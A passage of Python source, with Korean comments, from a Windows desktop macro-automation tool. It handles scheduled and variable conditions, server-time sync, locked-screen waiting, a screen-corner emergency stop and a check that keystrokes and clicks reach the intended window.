                        is_detected = target_text in current_text
                else:
                    # 글자에 >= 같은 크기 비교를 걸어두고 왜 안 걸리는지 찾게 두지 않는다.
                    self._warn_step(
                        f"변수 '{var_name}'은(는) 텍스트라서 '{var_op}' 비교를 할 수 없습니다"
                        f" (같다/다르다/포함만 됩니다)",
                        ValueError(var_op), once_key=f"var_text_cmp:{var_name}:{var_op}")
                    is_detected = False
            else:
                try:
                    var_target = float(target_raw)
                except (TypeError, ValueError):
                    var_target = 0.0
                current_val = float(current_raw)
                # 0.1을 열 번 더하면 속은 0.9999999999999999라 '1'과 달랐다(2027-01-02) - 소수 계산의 오차만큼은 같은 수로 본다.
                # 정수끼리는 정확히 비교한다(긴 주문번호).
                if (not (current_val.is_integer() and var_target.is_integer())
                        and math.isclose(current_val, var_target, rel_tol=1e-14, abs_tol=0.0)):
                    current_val = var_target
                if var_op == "==" and current_val == var_target: is_detected = True
                elif var_op == "!=" and current_val != var_target: is_detected = True
                elif var_op == ">=" and current_val >= var_target: is_detected = True
                elif var_op == "<=" and current_val <= var_target: is_detected = True
                elif var_op == ">" and current_val > var_target: is_detected = True
                elif var_op == "<" and current_val < var_target: is_detected = True
        elif c_type == "signal":
            # 📨 다른 프로그램이 보낸 신호. 화면을 훔쳐보는 대신 **알려주게** 하는 방식이라,
            # OCR/이미지 매칭과 달리 추측이 아니라 사실이다.
            #
            # 신호는 트리거가 준비되기 **전에** 도착하는 것이 오히려 기본이다(프로그램이 빨리
            # 끝나는 경우). 그래서 받아둔 것을 보관함에서 꺼내 본다 - 안 그러면 매크로가
            # 영원히 기다린다. 꺼내 쓰면 없어지는 것은 _consume_signal 쪽에 적어두었다.
            is_detected = self._consume_signal(
                cond.get("signal_name", ""), cond.get("signal_expect", "ok"))
        elif c_type == "time":
            # Real-world wall-clock scheduling (once at a specific date+time, or daily at a
            # time-of-day). Stateless by design: "is_detected" is only true for a short window
            # right after the target moment, computed fresh every call from wall-clock time - no
            # "did this already fire today" bookkeeping needed. daily naturally re-arms itself the
            # next day; once naturally never fires again after its one window passes.
            if not self._server_time_ready(cond, wait=monitor_id is None):
                return False                # 서버 시각을 아직 모른다 - 다른 감시를 막지 않고 다음 차례에 본다
            now = self._get_effective_now(cond)
            target_dt = self._get_time_condition_target(cond, now)
            if target_dt is not None:
                watched = (getattr(self, "_time_watch", None) or {}).get(self._time_watch_key(cond, monitor_id))
                if watched and target_dt > now and cond.get("time_mode", "once") == "daily":
                    # 자정을 넘겼다(23:59:50 회차를 00:00:20에 확인). 지켜보던 직전 회차가 남아 있으면 그것을 먼저 본다 -
                    # 예전엔 오늘 밤 회차만 봐서 늦게 잡지도, 놓쳤다고 알리지도 않았다.
                    previous = previous_daily_run(now, target_dt.hour, target_dt.minute, target_dt.second,
                                                  time_condition_weekdays(cond))
                    if watched["since"] <= previous and previous not in watched["done"]:
                        target_dt = previous
                remaining = (target_dt - now).total_seconds()
                # 한 번만 실행하는 예약인데 그 시각이 이미 지났으면 **영영 안 걸린다.**
                # 조용히 두면 매크로가 아무 일도 없이 서 있고, 사용자는 기다리는 중인지
                # 고장인지 알 수 없다. daily는 내일 다시 오므로 해당 없다.
                # 그 시각 전부터 지켜보던 실행이면 '이미 지났다'가 아니라 늦게 잡기·놓침 안내(_time_catch_up)가 말한다.
                if remaining < -1.0 and cond.get("time_mode", "once") != "daily" and not (
                        watched and watched["since"] <= target_dt):
                    self._warn_step(
                        f"⏰ '{cond.get('name') or ''}'의 예약 시각이 이미 지났습니다"
                        f" ({target_dt:%Y-%m-%d %H:%M:%S}) — 이 조건은 감지되지 않습니다."
                        " 날짜를 다시 정하거나 '매일'로 변경하세요",
                        ValueError(str(target_dt)),
                        once_key=f"time_past:{cond.get('name') or id(cond)}")
                if -1.0 <= remaining <= 0.03 and watched is not None and target_dt in watched["done"]:
                    # 이 실행에서 이미 쓴 회차다. 가을 서머타임에는 01:30(미국)·02:30(유럽)이 **두 번** 오는데,
                    # 예전엔 두 번 다 걸려 매일 보고서가 두 번 나갔다(4차 점검 A4).
                    is_detected = False
                elif -1.0 <= remaining <= 0.03:
                    if remaining > 0:
                        # Windows' own timer/sleep granularity (~15ms by default) is too coarse
                        # for "the click actually happens at the scheduled moment" precision, so
                        # for this last stretch we spin on a monotonic clock instead of sleeping.
                        self._precise_spin_wait(remaining)
                    is_detected = True
                    self._time_watch_note(cond, target_dt, now, "fired", monitor_id)
                else:
                    is_detected = self._time_catch_up(cond, target_dt, now, remaining, monitor_id)

        elif c_type not in CONDITION_TYPES:
            # **모르는 종류는 영원히 거짓이 된다.** 위 갈래를 전부 빗나가면 아무 일도
            # 없이 False로 떨어지고, 조건을 기다리는 트리거는 영영 안 걸린다. 사용자에게는
            # "트리거가 안 먹는다"로만 보이고, 화면의 조건 목록에는 멀쩡히 적혀 있으니
            # 원인을 짚을 단서가 없다.
            #
            # 바로 위 변수 조건은 이미 "없는 변수"를 알려주고 있었다 - 같은 자리에서
            # 종류 자체가 틀린 경우만 말이 없었다.
            #
            # 이미지/텍스트 조건은 화면이 없으면(screenshot_pil=None) 여기로 오는데,
            # 그건 판정을 건너뛰는 정상 경로라 목록에 있는 종류는 걸러낸다.
            self._warn_step(
                f"조건 '{cond.get('name') or ''}'의 종류 '{c_type}'을(를) 알 수 없어"
                f" 계속 '찾지 못함'으로 둡니다 (사용할 수 있는 값: {', '.join(CONDITION_TYPES)})",
                ValueError(bad_value_note(c_type)),
                once_key=f"cond_unknown_type:{c_type!r}")

        return is_detected

    def verify_conditions(self, condition_names):
        """Evaluate named postconditions once after a run and return a structured verdict."""
        requested = [str(name) for name in (condition_names or [])]
        by_name = {str(cond.get("name", "")): cond for cond in self.conditions}
        selected = [by_name.get(name) for name in requested]
        needs_screenshot = any(
            cond and cond.get("cond_type") in ("image", "text") for cond in selected)
        needs_ocr_full = any(cond and condition_needs_full_ocr(cond) for cond in selected)
        shot, text_full, origin = self._capture_for_conditions(needs_screenshot, needs_ocr_full)
        results = []
        for name, cond in zip(requested, selected):
            if cond is None:
                results.append({"name": name, "passed": False, "error": "조건을 찾을 수 없습니다."})
                continue
            ctype = cond.get("cond_type")
            if ctype in ("agent", "signal"):
                results.append({
                    "name": name, "type": ctype, "passed": False,
                    "error": "AI 판단·일회성 신호 조건은 종료 성공 검증에 사용할 수 없습니다.",
                })
                continue
            try:
                passed = bool(self._evaluate_single_condition(cond, shot, text_full, origin))
                results.append({"name": name, "type": ctype, "passed": passed})
            except Exception as exc:
                results.append({"name": name, "type": ctype, "passed": False, "error": str(exc)})
        return {"passed": bool(results) and all(item["passed"] for item in results),
                "conditions": results}

    @staticmethod
    def _time_watch_key(cond, monitor_id=None):
        """_time_watch의 열쇠. 백그라운드 감시는 감시마다 따로 - 조건 이름만 쓰면 같은 시간 조건을 쓰는 감시 둘 중 먼저 걸린
        쪽이 회차를 써 버려 아래 감시가 말없이 실행되지 않았다. 기다리는 트리거끼리는 예전처럼 조건 하나로 센다."""
        key = cond.get("name") or id(cond)
        return key if monitor_id is None else (key, monitor_id)

    def _time_watch_note(self, cond, target_dt, now, what, monitor_id=None):
        """이번 실행에서 이 시간 조건을 언제부터 지켜봤고 어느 회차를 이미 썼는지 적는다(_time_catch_up이 쓴다)."""
        watch = getattr(self, "_time_watch", None)
        if watch is None or not self.is_running:
            return None
        entry = watch.setdefault(self._time_watch_key(cond, monitor_id), {"since": now, "done": set()})
        if what in ("fired", "reported"):
            entry["done"].add(target_dt)
        return entry

    def _time_late_reason(self, entry, late):
        """시간 조건을 제 시각에 확인하지 못한 이유. 그 시각에 일시정지·절전이었던 것을 알면 그것을, 모르면 단정하지 않는다 -
        예전엔 늘 '다른 액션이 실행되고 있었습니다'라고 했다."""
        at = time.time() - late
        spans = list(getattr(self, "_pause_spans", None) or [])
        if self.is_paused and self._paused_since:
            spans.append((self._paused_since, time.time()))
        if any(start <= at <= end for start, end in spans):
            return "그때 매크로가 일시정지 상태였습니다"
        seen, awake = entry.get("seen"), window_utils.awake_seconds()
        if seen and awake is not None and seen[1] is not None:
            awake_since = awake - seen[1]           # 마지막 확인 뒤로 PC가 깨어 있던 시간
            if (time.time() - seen[0]) - awake_since >= 5 and awake_since < late:
                return "그때 PC가 절전 모드였습니다"
        return "다른 액션이나 화면 확인이 오래 걸렸을 수 있습니다"

    def _time_catch_up(self, cond, target_dt, now, remaining, monitor_id=None):
        """정한 시각 직후 1초 창을 **놓쳤을 때**. 예전 조건은 그 1초에만 참이라, 그때 엔진이 다른 일(같은 차례의
        화면 캡처·전체 화면 글자 읽기, 긴 대기)을 하고 있으면 그 회차가 말없이 지나갔다 - '매일'은 다음 날까지
        아무 말이 없었다. 그 시각 **전부터** 지켜보던 실행이면 TIME_CATCHUP_SECONDS 안에서 한 번 늦게 걸고,
        그보다 늦으면 놓쳤다고 남긴다. 회차마다 한 번만."""
        entry = self._time_watch_note(cond, target_dt, now, "seen", monitor_id)
        if entry is None:
            return False
        if remaining >= -1.0 or target_dt in entry["done"] or entry["since"] > target_dt:
            entry["seen"] = (time.time(), window_utils.awake_seconds())
            return False
        이름 = cond.get("name") or ""
        late = -remaining
        gap = _dst_gap_seconds(target_dt)
        if gap and late <= gap + TIME_CATCHUP_SECONDS:
            # 봄 서머타임: 02:00~03:00이 없는 날의 '02:30'. 시계가 01:59에서 03:00으로 뛰어 그 시각이 오지 않는다 -
            # 예전엔 "다른 단계가 끝나지 않아 놓쳤다"고 틀린 이유를 댔다. 뛰어넘은 바로 뒤에 한 번 실행한다.
            entry["done"].add(target_dt)
            if self.update_status:
                self.update_status(f"⏰ '{이름}' 예약 시각({target_dt:%H:%M:%S})은 오늘 서머타임 전환으로 없는 시각이라 "
                                   f"지금 실행합니다")
            return True
        if late <= TIME_CATCHUP_SECONDS:
            entry["done"].add(target_dt)
            if self.update_status:
                self.update_status(f"⏰ '{이름}' 예약 시각({target_dt:%H:%M:%S})을 {late:.0f}초 늦게 확인했습니다 — "
                                   f"{self._time_late_reason(entry, late)}")
            return True
        self._time_watch_note(cond, target_dt, now, "reported", monitor_id)
        다음 = ""
        if cond.get("time_mode", "once") == "daily":
            days = time_condition_weekdays(cond)
            if days is None:
                다음 = " 내일 같은 시각에 다시 대기합니다."
            else:
                nxt = next_daily_run(now, target_dt.hour, target_dt.minute, target_dt.second, days)
                다음 = f" 다음 회차({weekday_label(days)}) {nxt:%m-%d}({WEEKDAY_NAMES[nxt.weekday()]}) {nxt:%H:%M:%S}에 다시 대기합니다."
        self._warn_step(
            f"⏰ '{이름}' 예약 시각({target_dt:%Y-%m-%d %H:%M:%S})을 놓쳤습니다 — 그 시각부터 "
            f"{TIME_CATCHUP_SECONDS / 60:g}분 안에 확인하지 못했습니다. {self._time_late_reason(entry, late)}.{다음}",
            RuntimeError(str(target_dt)), once_key=f"time_missed:{이름}:{target_dt.isoformat()}")
        return False

    def _get_time_condition_target(self, cond, now):
        """Returns the naive local datetime this "⏰ 시간" condition's window opens at, or None if
        misconfigured. "daily" is resolved against `now`'s date every call (so it naturally
        re-arms the next day); "once" is a single fixed date+time.

        **설정이 깨졌으면 조용히 None을 돌려주지 않는다.** 그러면 이 조건은 영영 안 걸리는데
        화면의 조건 목록에는 멀쩡히 적혀 있어서, 사용자는 "트리거가 왜 안 먹지"만 남는다.
        가장 흔한 실수는 '한 번만'을 고르고 날짜를 안 적는 것이다. 형제들(없는 변수, 화면
        밖 검색 범위, 이미 지난 예약 시각)은 이미 전부 말해주고 있었다."""
        이름 = cond.get("name") or ""

        def _못쓴다(이유):
            self._warn_step(
                f"⏰ '{이름}'의 시간 설정을 사용할 수 없어 이 조건은 감지되지 않습니다: {이유}",
                ValueError(f"{cond.get('time_mode')}/{cond.get('scheduled_time')}/"
                           f"{cond.get('scheduled_date')}"),
                once_key=f"time_cond_bad:{이름}")
            return None

        time_str = cond.get("scheduled_time") or "00:00:00"
        try:
            parts = [int(p) for p in time_str.split(":")]
            while len(parts) < 3:
                parts.append(0)
            h, m, s = parts[0], parts[1], parts[2]
            if not (0 <= h <= 23 and 0 <= m <= 59 and 0 <= s <= 59):
                return _못쓴다(f"시각 '{time_str}'이(가) 범위를 벗어났습니다 (00:00:00~23:59:59)")
        except (ValueError, IndexError):
            return _못쓴다(f"시각 '{time_str}'을(를) 읽을 수 없습니다 (HH:MM 또는 HH:MM:SS)")

        mode = cond.get("time_mode", "once")
        if mode == "daily":
            # 요일을 골랐으면 고른 요일의 그 시각만 - 토요일의 '평일 09:00'은 월요일 09:00을 기다린다.
            return daily_time_target(now, h, m, s, time_condition_weekdays(cond))
        if mode != "once":
            return _못쓴다(f"'{mode}'는 모르는 반복 방식입니다 (once 또는 daily)")

        date_str = cond.get("scheduled_date") or ""
        if not date_str.strip():
            return _못쓴다("'한 번만'인데 날짜가 비어 있습니다 (매일 실행되게 하려면 '매일'을 선택하세요)")
        try:
            y, mo, d = [int(p) for p in date_str.split("-")]
            return datetime(y, mo, d, h, m, s)
        except (ValueError, IndexError):
            return _못쓴다(f"날짜 '{date_str}'을(를) 읽을 수 없습니다 (YYYY-MM-DD)")

    def _get_effective_now(self, cond):
        """Local wall-clock time, corrected by the cached server-time offset if this condition
        has a sync_url configured (empty/unset = trust the local system clock)."""
        sync_url = (cond.get("sync_url") or "").strip()
        if not sync_url:
            return datetime.now()
        offset = self._get_server_time_offset(sync_url)
        return datetime.now() + offset if offset is not None else datetime.now()

    def _server_time_ready(self, cond, wait=True):
        """서버 시각을 쓸 수 있거나(또는 받지 못한다는 것을 알았으면) True. 처음 받는 중이면 wait일 때만 기다린다 -
        백그라운드 감시는 기다리지 않아, 응답 없는 서버가 다른 감시를 막지 않는다."""
        sync_url = (cond.get("sync_url") or "").strip()
        if not sync_url:
            return True
        entry = self._server_time_entry(sync_url)
        running = self.is_running
        while wait and not entry["first"].wait(0.05):
            if running and not self.is_running:
                return False                # 기다리는 사이 정지했다
        if not entry["first"].is_set():
            return False
        if entry["offset"] is None:
            self._warn_step(
                f"⏰ 조건 '{cond.get('name') or ''}'의 '서버 시간 동기화' 주소에서 시각을 받지 못해 이 PC의 시계로 실행합니다. "
                "조건 수정 창의 '고급 설정'에서 주소를 확인하세요",
                ValueError(sync_url), once_key=f"time_sync_failed:{cond.get('name') or id(cond)}:{sync_url}")
        return True

    def _fetch_server_time_offset(self, url):
        """One HTTP HEAD request to `url`, reading the standard `Date` response header (every
        web server sends this) to compute (server_time - local_time). Compensates for request
        round-trip latency by treating the local reference point as the midpoint of the request
        (a standard NTP-style correction), since the Date header reflects the server's clock at
        the moment it started building the response. Returns None on any failure (caller falls
        back to the local system clock)."""
        try:
            import requests
            from email.utils import parsedate_to_datetime
            if "://" not in url:
                url = "https://" + url
            t0 = time.time()
            resp = requests.head(url, timeout=5)
            t1 = time.time()
            date_header = resp.headers.get("Date")
            if not date_header:
                return None
            server_dt = parsedate_to_datetime(date_header)
            if server_dt.tzinfo is not None:
                server_dt = server_dt.astimezone().replace(tzinfo=None)
            local_ref = datetime.fromtimestamp(t0 + (t1 - t0) / 2.0)
            return server_dt - local_ref
        except Exception:
            return None

    def _get_server_time_offset(self, url):
        return self._server_time_entry(url)["offset"]

    def _server_time_entry(self, url):
        """이 주소에서 마지막으로 받은 시각 차이(offset, 없으면 None)와 처음 답을 들었는지(first). 30초마다 **뒤에서** 새로 받는다 - 실패도 30초 기억하고, 실패하면 전에
        받은 값을 계속 쓴다. 예전엔 확인할 때마다 그 자리에서 기다려, 응답 없는 서버가 예약을 10초씩 늦췄다."""
        with self._time_sync_lock:
            entry = self._time_sync_cache.setdefault(
                url, {"offset": None, "due": 0.0, "busy": False, "first": threading.Event()})
            if entry["busy"] or time.monotonic() < entry["due"]:
                return entry
            entry["busy"] = True

        def refresh():
            try:
                offset = self._fetch_server_time_offset(url)
                if offset is not None:
                    entry["offset"] = offset
            finally:
                entry["due"] = time.monotonic() + 30.0
                entry["busy"] = False
                entry["first"].set()
        threading.Thread(target=refresh, daemon=True, name="ornel-server-time").start()
        return entry

    def _precise_spin_wait(self, seconds):
        """Busy-waits a short, bounded duration (expected: low tens of ms at most) with the
        current thread briefly bumped to TIME_CRITICAL priority, restored afterward. This is the
        same trick real low-latency software (games, audio engines) uses regardless of OS -
        sleeping/timers aren't precise enough for this, so we spin on a monotonic clock instead."""
        handle = None
        old_priority = None
        try:
            handle = ctypes.windll.kernel32.GetCurrentThread()
            old_priority = ctypes.windll.kernel32.GetThreadPriority(handle)
            ctypes.windll.kernel32.SetThreadPriority(handle, THREAD_PRIORITY_TIME_CRITICAL)
        except Exception:
            pass
        target_ts = time.perf_counter() + seconds
        while time.perf_counter() < target_ts:
            pass
        if handle is not None and old_priority is not None:
            try:
                ctypes.windll.kernel32.SetThreadPriority(handle, old_priority)
            except Exception:
                pass

    def _virtual_screen_origin(self):
        """가상 화면(모든 모니터를 합친 사각형)의 좌상단 좌표. 보통 (0,0)이지만, 주 모니터
        **왼쪽이나 위쪽**에 다른 모니터를 두면 음수가 된다.

        화면 좌표계와 캡처 이미지의 픽셀 좌표계가 이 값만큼 어긋난다. 모니터 1개일 때는
        (0,0)이라 둘이 같고, 그래서 지금까지 이 변환 없이도 문제가 없었다."""
        try:
            import ctypes
            u = ctypes.windll.user32
            return u.GetSystemMetrics(76), u.GetSystemMetrics(77)  # SM_XVIRTUALSCREEN/Y
        except Exception:
            return 0, 0

    # 좌표를 직접 찍는 액션들. 화면 인식 클릭(find_click)은 화면에서 찾아낸 자리를 쓰므로
    # 저장된 coords가 의미 없어 여기 넣지 않는다.
    _COORD_ACTION_TYPES = ("single", "right", "middle", "multi", "drag",
                           "scroll_up", "scroll_down", "record")

    def _virtual_screen_rect(self):
        """모든 모니터를 합친 사각형 (left, top, right, bottom). 알 수 없으면 None.

        주 모니터만 보면 안 된다 - 보조 모니터가 오른쪽에 있으면 x가 1920을 넘는 좌표가
        **정상**이다. 그걸 화면 밖이라고 알리면 멀쩡한 매크로마다 경고가 뜬다."""
        try:
            import ctypes
            u = ctypes.windll.user32
            left, top = u.GetSystemMetrics(76), u.GetSystemMetrics(77)
            width, height = u.GetSystemMetrics(78), u.GetSystemMetrics(79)
            if width <= 0 or height <= 0:
                return None
            return left, top, left + width, top + height
        except Exception:
            return None

    # 키보드처럼 **맨 앞 창**에 들어가는 액션. 좌표 액션은 그 좌표 아래 창을 본다.
    _KEYBOARD_ACTION_TYPES = ("key_down", "paste")
    _INPUT_BLOCK_CHECK_TTL = 2.0

    SCREEN_LOCK_POLL_SECONDS = 1.0

    def _wait_for_usable_screen(self):
        """🔒 화면이 잠겨 있거나 UAC 보안 화면이 떠 있으면 **풀릴 때까지 기다린다**(실행 중일 때만).

        예전엔 잠긴 화면에 그대로 입력·캡처를 해서, 캡처가 기술 오류로 멈추거나 커서 위치가 (0,0)으로 읽혀
        '모서리 긴급 정지'로 끝나(사용자 탓으로 기록), 키는 조용히 사라졌다. 기다리는 동안은 입력하지 않는다.
        전체 실행 시간 제한은 그대로 흐른다. 사람에게 알리기는 실행 스레드에서 한 번만(감시 스레드는 조용히)."""
        if self.dry_run or not self.is_running:
            return
        try:
            # **분명히 잠겼다(False)고 확인될 때만** 기다린다. 확인할 수 없으면(None·오류) 예전처럼 진행한다 -
            # 확인 수단이 이상한 PC에서 매크로가 영원히 기다리는 쪽이 더 나쁘다.
            if window_utils.screen_usable() is not False:
                return
        except Exception:
            return
        speaker = threading.current_thread() is getattr(self, "macro_thread", None)
        started = time.monotonic()
        if speaker:
            message = "🔒 화면이 잠겨 있거나 보안 화면(UAC)이 열려 있어 입력하지 않고 대기합니다. 풀리면 계속합니다."
            if self.update_status:
                self.update_status(message)
            if self.notify_alert_callback and not self.dry_run:
                try:
                    self.notify_alert_callback(f"🔒 '{self.macro_name or '매크로'}' — {message}", False)
                except TypeError:
                    self.notify_alert_callback(message)
                except Exception:
                    pass
        while self.is_running:
            try:
                if window_utils.screen_usable() is not False:
                    break
            except Exception:
                break
            self._wait_while_paused()
            self._check_global_duration()
            time.sleep(self.SCREEN_LOCK_POLL_SECONDS)
        if speaker and self.is_running and self.update_status:
            self.update_status(f"🔓 화면이 풀려 계속합니다({int(time.monotonic() - started)}초 대기했습니다).")

    # 묶은 창이 맨 앞으로 올라오기를 한 번 기다리는 시간(앞으로 가져오기를 부탁한 뒤).
    BOUND_FOCUS_SETTLE_SECONDS = 0.15

    def _send_input(self, send, *args, **kwargs):
        """마우스·키보드 입력을 내보내는 **유일한 문**. 멈춘 뒤에는 아무것도 내보내지 않는다.

        멈추기는 is_running만 끄고 실행 스레드를 0.1초만 기다린 뒤 '정지했습니다'를 띄운다. 예전엔 입력 직전의
        창 확인(_guard_bound_input, 창에 묶었으면 0.15초 넘게)이나 끌기의 '옮기기→누르기' 사이에 멈추면, 그 뒤에
        클릭·키·붙여넣기가 하나 더 나갔다 - 끌기는 누르기 뒤 바로 놓아 클릭 한 번이 됐다(실측). 그래서 입력은
        전부 여기를 지나 **보내기 바로 전에** 멈춤을 본다. 놓기(mouseUp·keyboard.release·배경 mouse_up)는 여기를
        지나지 않는다 - 멈춘 뒤에도 눌린 것은 풀어야 한다. test_promises_hold가 직접 부르는 자리를 막는다."""
        self._step_acts()       # 정지를 보기 **전에** 적는다 - 보낸 것을 '아직 안 했다'고 남기는 틈이 없게
        if not self.is_running:
            raise MacroTriggerException()
        try:
            return send(*args, **kwargs)
        finally:
            self._note_own_corner_move(args, kwargs)

    # --- 🛑 모서리 비상 정지 -------------------------------------------------------------------
    # pyautogui는 마우스 함수를 부를 때만 모서리를 본다. 키·붙여넣기(keyboard)와 대기 중에는 아무도 보지 않아, 도움말의
    # '즉시 정지'와 달리 키와 대기만 있는 매크로는 커서를 모서리에 둬도 끝까지 돌았다(2027-01-01).
    # 실행 중에 사용자가 모서리 밖에서 모서리로 옮겨 1초 이상 둔 것만 본다: 시작할 때부터 모서리에 치워 둔 마우스,
    # 매크로가 스스로 모서리로 옮긴 커서, 일시정지 중에 옮긴 것은 정지가 아니다(그 상태의 클릭은 예전처럼 pyautogui가 막는다).
    # 따로 도는 스레드가 본다 - 대기 자리마다 넣으면 빠뜨리고, 글자 읽기 한 번(1초 넘게)이나 AI 답 대기 동안은 볼 수 없다.
    # 최대화한 창을 닫으려고 오른쪽 위 끝까지 밀었다가 떠나는 동작으로 멈추지 않게, 1초 이상 머물 때만 정지한다.
    CORNER_HOLD_SECONDS = 1.0
    CORNER_POLL_SECONDS = 0.1
    CORNER_GAP_SECONDS = 0.5    # 이보다 오래 못 봤으면(절전 등) 그사이 벗어났을 수 있다 - 처음부터 다시 잰다
    _corner_since = None        # 커서를 모서리에서 처음 본 시각 - 벗어나면 처음부터 다시 잰다
    _corner_seen = 0.0          # 마지막으로 확인한 시각
    _corner_armed = False       # 이번 실행에서 커서를 모서리 밖에서 본 뒤인가
    _asking_human = 0           # 사용자가 답을 고르는 중(마우스를 쓰는 때다)
    # 실제 마우스·키 입력을 보내는 액션. 하나도 없는 매크로(웹·명령·파일·알림)는 사용자가 마우스를 구석에 치워 두고 돌린다.
    _SENDS_INPUT_TYPES = frozenset({*_COORD_ACTION_TYPES, "key_down", "paste", "find_click", "ui_element"})

    def _actions_in_run(self):
        """이번 실행의 사이클(트리거가 부르는 사이클까지)에 든, 꺼 두지 않은 액션들."""
        ids, todo, seen = [], [], set()

        def cycle(raw):
            index = self._reference_index(raw, len(self.cycles))
            if index is not None and index not in seen:
                seen.add(index)
                todo.append(index)

        def trigger(cfg):
            if cfg.get("target_type", "cycle") == "cycle":
                cycle(cfg.get("target_index", 0))
            elif cfg.get("target_type") == "action":
                ids.append(cfg.get("action_id"))
            for value in list(cfg.values()):
                for task in value if isinstance(value, list) else ():
                    if isinstance(task, dict) and task.get("target_type") == "cycle":
                        cycle(task.get("target_id"))
                    elif isinstance(task, dict) and task.get("target_type") == "action":
                        ids.append(task.get("target_id"))
            if "change_order" in [v for v in cfg.values() if isinstance(v, str)]:
                for part in str(cfg.get("new_order", "1")).split("-"):
                    if part.strip().isdecimal():
                        cycle(int(part) - 1)

        for item in self._get_sequence_to_run():
            if isinstance(item, dict):
                trigger(item) if item.get("type") == "trigger" else cycle(item.get("cycle_index", 0))
        while todo:
            for step in self.cycles[todo.pop()].get("actions") or []:
                if isinstance(step, dict) and step_is_enabled(step):
                    trigger(step) if step.get("type") == "trigger" else ids.append(step.get("action_id"))
        return [self.actions[i] for i in ids if isinstance(i, str) and isinstance(self.actions.get(i), dict)]

    def _wants_corner_watch(self, dry_run=False):
        """리허설(입력 없음), 입력 액션이 없는 매크로, 배경 입력 매크로(사용자가 PC를 함께 쓴다)에서는 보지 않는다."""
        if dry_run or not pyautogui.FAILSAFE:
            return False
        return self._input_needs_corner_watch(self._actions_in_run())

    def _input_needs_corner_watch(self, actions):
        return (any(a.get("type") in self._SENDS_INPUT_TYPES for a in actions)
                and not any(a.get("input_mode") == "background" for a in actions))

    def _corner_watch_loop(self, stop_event, generation):
        while not stop_event.wait(self.CORNER_POLL_SECONDS):
            if not self.is_running or generation != self._run_generation:
                return
            if not self._corner_held():
                continue
            # 실행 스레드는 is_running이 꺼지면 곧 끝나 실행 기록을 닫는다. 이유를 다 적을 때까지 이 잠금으로 기다리게 한다 -
            # 아니면 모서리로 정지한 실행이 '끝까지 실행함'으로 남고 실패 알림도 가지 않는다(_wait_for_failsafe_record).
            with self._run_start_lock, self._failsafe_lock:
                if self.is_running and generation == self._run_generation:
                    self._failsafe_stop()
            return

    def _wait_for_failsafe_record(self):
        if self._failsafe_lock.acquire(timeout=5):
            self._failsafe_lock.release()

    def _cursor_cornered(self):
        """커서가 주 모니터의 모서리인가. 읽지 못했거나 잠긴 화면·UAC 화면이면 None(판단하지 않는다)."""
        point = window_utils.cursor_position()
        if point is None:
            return None
        if point not in pyautogui.FAILSAFE_POINTS:
            return False
        # 잠기는 순간의 (0, 0)은 사용자가 옮긴 것이 아니다 - 쓸 수 있는 화면인지 본 **뒤에** 한 번 더 읽어 같을 때만 믿는다.
        if not window_utils.screen_usable() or window_utils.cursor_position() != point:
            return None
        return True

    def _corner_held(self):
        """사용자가 커서를 모서리로 옮겨 CORNER_HOLD_SECONDS 이상 두었는가. 감시 스레드가 CORNER_POLL_SECONDS마다 부른다."""
        now = time.monotonic()
        seen, self._corner_seen = self._corner_seen, now
        if self.is_paused or self.step_mode or self._asking_human:
            self._corner_armed = False          # 그동안 모서리로 옮긴 마우스는 비상 정지가 아니다
            return False
        cornered = self._cursor_cornered()
        if cornered is False:
            self._corner_armed = True
        if not cornered or not self._corner_armed:
            self._corner_since = None
            return False
        if self._corner_since is None or now - seen > self.CORNER_GAP_SECONDS:
            self._corner_since = now
        return now - self._corner_since >= self.CORNER_HOLD_SECONDS

    def _note_own_corner_move(self, args, kwargs):
        """매크로가 방금 커서를 모서리로 옮겼으면 사용자가 옮긴 것으로 보지 않는다(목표가 모서리일 때만)."""
        if not self._corner_armed:
            return
        x, y = kwargs.get("x", args[0] if args else None), kwargs.get("y", args[1] if len(args) > 1 else None)
        if not isinstance(x, (int, float)) or not isinstance(y, (int, float)):
            return
        right, bottom = max(p[0] for p in pyautogui.FAILSAFE_POINTS), max(p[1] for p in pyautogui.FAILSAFE_POINTS)
        if (x <= 0 or x >= right) and (y <= 0 or y >= bottom):      # 화면 밖 좌표는 Windows가 가장자리로 붙인다
            self._corner_armed = False

    def _failsafe_stop(self):
        """모서리 비상 정지를 알리고 기록한다. 마우스 함수에서 걸린 것(_macro_loop의 FailSafeException)과 같은 글이다."""
        self.is_running = False
        if self.update_status:
            self.update_status("정지했습니다 (마우스를 화면 모서리로 이동해 긴급 정지됨).")
            if self._single_action_test:
                return          # 액션 하나의 시험 실행은 실행 기록에 남지 않는다
            self._record_failure(
                "user_failsafe",
                "마우스가 화면 모서리에 닿아 긴급 정지했습니다.",
                outcome="매크로 정지")

    def _guard_bound_input(self, point=None, action=None):
        """🪟 창에 연결된 사이클에서 **입력이 정말 그 창으로 가는지** 확인한다. 아니면 멈춘다.

        창 묶기는 좌표의 기준점을 정할 뿐, 보통 입력(pyautogui·keyboard)은 Windows가 정한 곳 -
        키는 맨 앞 창, 클릭은 그 자리에 보이는 창 - 으로 간다. 묶은 창이 뒤에 있거나 다른 창이 그 자리를
        가리면 글자와 Enter가 엉뚱한 프로그램(AI 대화창·메신저)으로 들어갔다. 비밀값 붙여넣기면
        비밀번호가 그대로 나간다. 그래서 키·붙여넣기 전에는 맨 앞 창을, 클릭·스크롤·끌기 전에는 그 자리의
        창을 보고, 같은 프로그램이 아니면 묶은 창을 한 번 앞으로 불러 본 뒤에도 아니면 **멈춘다**.

        point: 클릭할 화면 좌표. None이면 키 입력(맨 앞 창을 본다). 배경 입력·리허설·묶지 않은
        사이클에서는 아무것도 하지 않는다(배경 입력은 창에 직접 보낸다)."""
        if point is not None and not self.dry_run:
            # 누를 자리에 Ornel 자기 창(실행 상태 바·승인 알림)이 있으면 먼저 비킨다(4차 점검 A6) - 묶지 않은 사이클은
            # 그대로 상태 바를 눌렀고, 묶은 사이클은 "'Ornel 실행 상태'가 가리고 있어 멈췄습니다"로 실패했다.
            avoid = getattr(self, "overlay_avoid_callback", None)
            if avoid:
                try:
                    if avoid(int(point[0]), int(point[1])):
                        time.sleep(0.05)       # 창이 옮겨진 뒤 그 자리의 창을 다시 본다
                except Exception:
                    pass
        if not self.dry_run:
            self._stop_if_own_window_covers(point)
        bound = getattr(self, "_current_bound_hwnd", None)
        if not bound or self.dry_run:
            if not self.dry_run:
                self._note_last_input_window(point)
            return

        def look():
            if point is None:
                seen = window_utils.foreground_window()
            else:
                seen = window_utils.window_from_point(int(point[0]), int(point[1]))
            return seen, window_utils.same_program_window(seen, bound)

        try:
            seen, ok = look()
            if not ok:
